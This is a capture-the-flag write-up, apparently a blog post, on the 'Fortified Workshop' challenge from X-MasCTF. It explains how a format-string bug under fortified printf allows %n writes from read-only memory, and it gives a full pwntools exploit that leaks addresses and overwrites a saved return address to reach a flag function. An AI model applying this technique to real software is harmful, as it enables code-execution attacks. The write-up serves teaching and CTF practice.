+++
date = '2026-12-19'
draft = false
title = 'Fortified Workshop'
categories = ["X-MasCTF", "binary exploitation"]
+++

### Prepping the binary

We see that we are given a custom `libc.so.6` and `ld-linux-x86-64.so.2` file. So I first patched the binary to use these files
instead of using my default system files using :

```sh
patchelf --set-interpreter "$PWD/ld-linux-x86-64.so.2" workshop
patchelf --set-rpath '$ORIGIN' workshop
```

### Checking the protections

Checking the protections in the binary using 

```sh
pwn checksec ./workshop

```
reveals that all the modern protections are turned on by default:

![alt](/Images/for.png)

- So as we can see that the binary has stack canary turned on which means stack overflow is going to be a problem for us.
- Also the binary is compiled with FULL RELRO which means overwriting the GOT table and .fini_array sections is out of the 
question.
- Also NX is turned on which means that we cannot inject shellcode into the binary for arbitrary code execution.
- Also PIE is enabled which means we don't know the runtime address of the binary.
- FORTIFY is turned on , and also the challenge name contains that so that may be something we can work with.

### Testing random strings:

![alt](/Images/fortify2.png)

From the output above we establish 2 things:
- We have a format string vulnerability.
- We can observe that sequential argument access is allowed, whereas positional argument access with gaps is rejected. This is due to the additional format-string validation performed by fortified printf (__printf_chk) under _FORTIFY_SOURCE.

### Deep Diving into the binary:

Reversing the binary in Ghidra : 

![alt](/Images/fortify3.png)

We can see that the program requests a memory region with RW permissions enabled and stores the string entered by the client there.
Then it removes the W permission from that region of memory thus making it read only. and then prints that string present there as a format string using the `__printf_chk` function and that's where the vulnerability arises. Going over the code of `__printf_chk` we can see that :

![alt](/Images/fortify4.png)

`__printf_chk` allows `%n` modifiers if the format string is present in read-only memory and in our case it does so that means we can do arbitrary write using the format string vulnerability.


Also there is this function called `deliver_nice_list` that prints the flag. Which means we have to redirect execution to this 
function.

### Exploitation:

My plan is as follows : 

- To leak the runtime base address of the binary so that we can know the address of `deliver_nice_list` during runtime.
- Then we will leak the stack address where the return address of the current frame is stored.
- Overwrite the return address with the address of the `deliver_nice_list` using the format string vulnerability.

To get the various leaks , I leaked the entire stack using many sequential `%p`'s and then compared the given output addresses
to see if any of them leaked the runtime address of the binary and any kind of stack address using gdb.
From the output I found 2 interesting values, the 71st leaked address gave us the runtime address of the `deliver_nice_list` function and the 76th address gave us a stack address that is always 0x110 above the address where the return address is stored.


So now that we have 2 addresses we can proceed to the 3rd stage of our exploit. Since we have already exhausted our first shot , we have remaining 7 which means that we can leverage these to write parts of the address at a time instead of all at once.
I thought of going with writing 2 bytes at a time.

I achieved it through this :

```python
def write_2bytes(target, value):
    width = (value - 9) & 0xffff
    if width == 0:
        width = 65536

    fmt = f"%{width}c".encode() + b"%c" * 9 + b"%hn"
    return fmt.ljust(32, b"A") + p64(target)
```

I put the target address at the last instead of at the first since the null bytes in the address prematurely terminated the format string. 
Then I analysed the stack layout and found that the first 8-byte chunk of the input buffer corresponds to variadic argument 7. Since the fmt-string is padded to 32 bytes i.e 4 8-byte chunks ; the appended target address occupies variadic argument 11 (7 + (32 / 8)).
The `%hn` specifier then writes the lower 16 bits of the number of characters printed so far to the address stored in that argument. The width is calculated as `(value - 9) & 0xffff` to account for the 9 %c conversions, each contributing one character to the output count.

Then we looped over the the address of the `deliver_nice_list` func and wrote 2 bytes of it to the stack address containing the return address. This requires only 4 shots. For the left 3 shots we just send an empty line.


Here is the entire code :
```python
from pwn import *

elf = ELF("./workshop", checksec=False)
context.binary = elf

def write_2bytes(target, value):
    width = (value - 9) & 0xffff
    if width == 0:
        width = 65536

    fmt = f"%{width}c".encode() + b"%c" * 9 + b"%hn"
    return fmt.ljust(32, b"A") + p64(target)

def write_qword(p, target, value):
    for i in range(4):
        halfword = (value >> (16 * i)) & 0xffff
        payload = write_2bytes(target + 2 * i, halfword)

        p.sendline(payload)

        # Synchronize with the next shot.
        if i < 3:
            p.recvuntil(f"[shot {i + 2}] > ".encode())

    log.success(f"Wrote {hex(value)} to {hex(target)}")

SAVED_RIP_STACK_OFFSET = 0x110

p = remote("workshop.samurai.nu", 1337) 

p.recvuntil(b"[shot 0] > ")

# Leaking the majority of the stack
payload = b"%p." * 150 
p.sendline(payload)

output = p.recvuntil(b"[shot 1] > ", drop=True).decode()

# Getting the leaks
deliver_nice_list_addr = int(output.split(".")[70], 16)
rip_addr = int(output.split(".")[75], 16) - SAVED_RIP_STACK_OFFSET

write_qword(p, rip_addr, deliver_nice_list_addr)

for shot in range(5, 8):
    p.sendlineafter(f"[shot {shot}] > ".encode(), b"")

p.interactive()
```

Running the above gives the flag : 

![alt](/Images/fortify5.png)
